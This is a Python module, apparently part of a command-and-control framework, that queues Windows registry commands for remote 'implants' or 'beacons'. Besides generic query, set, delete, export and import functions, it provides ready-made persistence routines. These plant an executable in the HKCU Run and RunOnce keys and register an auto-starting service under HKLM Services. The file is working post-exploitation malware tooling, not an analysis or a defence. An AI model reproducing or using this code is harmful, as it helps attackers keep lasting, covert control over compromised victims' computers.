"""
Registry Manager — Windows registry manipulation
"""

import time
from typing import Dict, List, Optional, Any

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db


class RegistryManager:
    """
    Windows registry manipulation module
    
    Methods:
    - Query registry keys
    - Set registry values
    - Delete registry keys
    - Create registry keys
    - Export registry hives
    - Import registry hives
    """
    
    @staticmethod
    def query_key(implant_id: str, key_path: str) -> Optional[int]:
        """
        Query a registry key
        
        Args:
            implant_id: Beacon ID
            key_path: Registry key path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, f"reg query {key_path}")
    
    @staticmethod
    def query_value(implant_id: str, key_path: str, value_name: str) -> Optional[int]:
        """
        Query a registry value
        
        Args:
            implant_id: Beacon ID
            key_path: Registry key path
            value_name: Value name
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, f"reg query {key_path} /v {value_name}")
    
    @staticmethod
    def set_value(implant_id: str, key_path: str, value_name: str, value_data: str, value_type: str = "REG_SZ") -> Optional[int]:
        """
        Set a registry value
        
        Args:
            implant_id: Beacon ID
            key_path: Registry key path
            value_name: Value name
            value_data: Value data
            value_type: Value type (REG_SZ, REG_DWORD, etc.)
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'reg add {key_path} /v {value_name} /t {value_type} /d "{value_data}" /f'
        )
    
    @staticmethod
    def delete_key(implant_id: str, key_path: str) -> Optional[int]:
        """
        Delete a registry key
        
        Args:
            implant_id: Beacon ID
            key_path: Registry key path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, f"reg delete {key_path} /f")
    
    @staticmethod
    def delete_value(implant_id: str, key_path: str, value_name: str) -> Optional[int]:
        """
        Delete a registry value
        
        Args:
            implant_id: Beacon ID
            key_path: Registry key path
            value_name: Value name
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, f"reg delete {key_path} /v {value_name} /f")
    
    @staticmethod
    def create_key(implant_id: str, key_path: str) -> Optional[int]:
        """
        Create a registry key
        
        Args:
            implant_id: Beacon ID
            key_path: Registry key path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, f"reg add {key_path} /f")
    
    @staticmethod
    def export_hive(implant_id: str, key_path: str, file_path: str) -> Optional[int]:
        """
        Export a registry hive
        
        Args:
            implant_id: Beacon ID
            key_path: Registry key path
            file_path: Output file path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, f"reg export {key_path} {file_path}")
    
    @staticmethod
    def import_hive(implant_id: str, file_path: str) -> Optional[int]:
        """
        Import a registry hive
        
        Args:
            implant_id: Beacon ID
            file_path: Registry file path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, f"reg import {file_path}")
    
    @staticmethod
    def set_persistence_run(implant_id: str, name: str, path: str) -> Optional[int]:
        """
        Set registry Run persistence
        
        Args:
            implant_id: Beacon ID
            name: Value name
            path: Executable path
            
        Returns:
            Task ID or None
        """
        return RegistryManager.set_value(
            implant_id,
            "HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
            name,
            path
        )
    
    @staticmethod
    def set_persistence_runonce(implant_id: str, name: str, path: str) -> Optional[int]:
        """
        Set registry RunOnce persistence
        
        Args:
            implant_id: Beacon ID
            name: Value name
            path: Executable path
            
        Returns:
            Task ID or None
        """
        return RegistryManager.set_value(
            implant_id,
            "HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce",
            name,
            path
        )
    
    @staticmethod
    def set_persistence_services(implant_id: str, name: str, path: str) -> Optional[int]:
        """
        Set registry service persistence
        
        Args:
            implant_id: Beacon ID
            name: Service name
            path: Executable path
            
        Returns:
            Task ID or None
        """
        key_path = f"HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Services\\{name}"
        results = []
        results.append(RegistryManager.create_key(implant_id, key_path))
        results.append(RegistryManager.set_value(implant_id, key_path, "ImagePath", path))
        results.append(RegistryManager.set_value(implant_id, key_path, "Start", "2", "REG_DWORD"))
        return results
